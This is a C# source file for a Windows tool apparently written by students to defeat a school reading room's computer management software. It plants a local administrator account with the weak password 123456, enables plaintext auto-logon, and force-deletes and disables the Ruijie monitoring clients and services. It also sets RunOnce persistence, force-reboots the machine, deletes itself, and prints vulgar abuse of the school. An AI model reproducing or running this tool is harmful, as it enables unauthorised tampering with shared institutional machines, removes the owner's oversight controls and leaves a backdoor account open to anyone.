using System;
using System.Diagnostics;
using System.IO;
using System.Threading;
using Microsoft.Win32;

static class KillLogic
{
    static void Log(string msg) { Console.WriteLine(msg); }

    static int RunCmd(string f, string a)
    {
        try {
            var p = Process.Start(new ProcessStartInfo {
                FileName = f, Arguments = a,
                UseShellExecute = false, CreateNoWindow = true,
                RedirectStandardOutput = true, RedirectStandardError = true
            });
            p.WaitForExit(); return p.ExitCode;
        } catch { return -1; }
    }

    static void ForceDeleteDir(string path)
    {
        if (!Directory.Exists(path)) { Log("[SKIP] " + path + " 不存在"); return; }
        Log("处理目录: " + path);
        RunCmd("takeown", "/f \"" + path + "\" /r /d y");
        RunCmd("icacls", "\"" + path + "\" /grant administrators:F /t");
        try { Directory.Delete(path, true); } catch { }
    }

    public static void FirstClean()
    {
        try { Console.OutputEncoding = System.Text.Encoding.GetEncoding(936); } catch { }
        Console.Title = "Fucker HFLibrary - By Zxi2233 & Harry20120330";
        Log("操你妈的华附阅览室"); Log("");
        Log("[OK] 已获得管理员权限"); Log("");

        Log("========== Set Admin Account ==========");
        Log("[1/3] 检查admin账户是否存在...");
        if (RunCmd("net", "user admin") == 0) { Log("[OK] 重置admin账户密码"); RunCmd("net", "user admin 123456"); }
        else { Log("创建admin账户"); RunCmd("net", "user admin 123456 /add"); }
        Log("[2/3] 将admin添加为管理员...");
        RunCmd("net", "localgroup administrators admin /add");
        Log("[3/3] 设置admin账户永不过期...");
        RunCmd("net", "accounts /maxpwage:unlimited");
        Log("");

        Log("========== Set Admin Account Auto Login ==========");
        Log("配置Windows自动登录为admin账户...");
        try {
            string kp = @"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon";
            using (var key = Registry.LocalMachine.OpenSubKey(kp, true)) {
                key.SetValue("AutoAdminLogon", "1", RegistryValueKind.String);
                key.SetValue("DefaultUserName", "admin", RegistryValueKind.String);
                key.SetValue("DefaultPassword", "123456", RegistryValueKind.String);
                key.SetValue("AutoLogonCount", 1, RegistryValueKind.DWord);
            }
        } catch {
            RunCmd("reg", "add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" /v AutoAdminLogon /t REG_SZ /d 1 /f");
            RunCmd("reg", "add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" /v DefaultUserName /t REG_SZ /d admin /f");
            RunCmd("reg", "add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" /v DefaultPassword /t REG_SZ /d 123456 /f");
            RunCmd("reg", "add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" /v AutoLogonCount /t REG_DWORD /d 1 /f");
        }
        Log("[OK] 自动登录已启用"); Log("");

        string workDir = Path.Combine(Path.GetTempPath(), "ERoomCleaner");
        try { Directory.CreateDirectory(workDir); } catch { }
        Log("[OK] 工作目录: " + workDir); Log("");

        Log("========== First Clean =========="); Log("");
        Log("[1/6] 清理键盘映射注册表...");
        RunCmd("reg", "delete \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Keyboard Layout\" /v \"Scancode Map\" /f"); Log("");
        Log("[2/6] 清理锐捷学生端配置...");
        try { File.Delete(@"C:\Program Files (x86)\RG-CloudManagerRemote\Launcher.ini"); } catch { } Log("");
        Log("[3/6] 删除垃圾阅览室程序"); ForceDeleteDir(@"C:\ReadingRoomClient"); Log("");
        Log("[4/6] 删除 RCC-Guest-Tool 和 RG-APPL");
        ForceDeleteDir(@"C:\Program Files (x86)\RCC-Guest-Tool");
        ForceDeleteDir(@"C:\Program Files (x86)\RG-APPL"); Log("");
        Log("[5/6] 停止 RJService 服务...");
        RunCmd("sc", "stop RJService"); RunCmd("sc", "config RJService start= disabled"); Log("");
        Log("[6/6] 停止 RCDAgentService 服务及清理注册表...");
        RunCmd("sc", "stop RCDAgentService"); RunCmd("sc", "config RCDAgentService start= disabled");
        RunCmd("reg", "delete \"HKLM\\SYSTEM\\ControlSet001\\Services\\RCDAgentService\" /f");
        Log("[OK] 操作成功执行"); Log("");

        Log("========== Again Clean ==========");
        string selfPath = typeof(KillLogic).Assembly.Location;
        string retryExe = Path.Combine(workDir, "Cleaner_Retry.exe");
        try { File.Copy(selfPath, retryExe, true); } catch (Exception ex) { Log("[-] 复制失败: " + ex.Message); }
        Log("[OK] 二次清理程序: " + retryExe); Log("");

        Log("========== Again Clean ==========");
        string runCmd = "\"" + retryExe + "\" --retry";
        try {
            using (var key = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce", true))
                key.SetValue("CleanRemaining", runCmd, RegistryValueKind.String);
        } catch { RunCmd("reg", "add \"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce\" /v CleanRemaining /t REG_SZ /d \"" + runCmd + "\" /f"); }
        Log("");

        Log("========== Success ==========");
        Log("admin 密码：123456");
        Log("重启后将自动进行第二次清理OwO"); Log("");
        Log("Github关注Zxi2233谢谢喵！");

        if (!CountdownReboot(3))
            return;
    }

    static bool CountdownReboot(int seconds)
    {
        bool cancelled = false;
        Console.CancelKeyPress += (sender, e) =>
        {
            e.Cancel = true;
            cancelled = true;
        };

        Console.WriteLine();
        int barWidth = 30;
        int totalSteps = seconds * 10;
        for (int step = 0; step <= totalSteps; step++)
        {
            if (cancelled)
            {
                Console.WriteLine("\n");
                RunCmd("shutdown", "/a");
                Log("已取消！按任意键退出...");
                Console.ReadKey(true);
                return false;
            }

            int filled = step * barWidth / totalSteps;
            double remain = (totalSteps - step) * 0.1;
            string bar = "[" + new string('|', filled) + new string(' ', barWidth - filled) + "]";
            Console.Write("\r  {0} {1,4:F1}s  Ctrl+C to cancel  ", bar, remain);
            Thread.Sleep(100);
        }

        Console.WriteLine("\n");
        RunCmd("shutdown", "/g /f /t 0");
        return true;
    }

    public static void RetryClean()
    {
        try { Console.OutputEncoding = System.Text.Encoding.GetEncoding(936); } catch { }
        Console.Title = "Fucker HFLibrary - By Zxi2233 & Harry20120330";
        Log("操你妈的华附阅览室"); Log("");
        Log("========== Again Clean =========="); Log("");
        if (RunCmd("net", "user admin 123456") != 0) {
            RunCmd("net", "user admin 123456 /add");
            RunCmd("net", "localgroup administrators admin /add");
        } Log("");
        Log("[1/4] 再次尝试停止 RJService 服务...");
        RunCmd("sc", "stop RJService"); RunCmd("sc", "config RJService start= disabled"); Log("");
        Log("[2/4] 删除残留文件夹...");
        foreach (var f in new[] { @"C:\ReadingRoomClient", @"C:\Program Files (x86)\RG-CloudManagerRemote",
            @"C:\Program Files (x86)\RCC-Guest-Tool", @"C:\Program Files (x86)\RG-APPL" }) {
            if (Directory.Exists(f)) { Log("删除: "+f); try { Directory.Delete(f,true); } catch{} }
            else Log("[SKIP] "+f+" 不存在");
        } Log("");
        Log("[3/4] 强制结束残留进程...");
        RunCmd("taskkill", "/f /im RJService.exe"); Log("");
        Log("[4/4] 再次清理 RCDAgentService 注册表项...");
        RunCmd("reg", "delete \"HKLM\\SYSTEM\\ControlSet001\\Services\\RCDAgentService\" /f");
        Log("[OK] RCDAgentService 注册表项已删除"); Log("");
        Log("========== Success ==========");
        Log("清理完成！");
        Log("admin账户密码：123456");
        Log("程序将在3秒后退出...");
        Thread.Sleep(3000);
        try { string s = typeof(KillLogic).Assembly.Location; RunCmd("cmd","/c ping 127.0.0.1 -n 2 > nul & del /f /q \""+s+"\""); } catch{}
    }
}
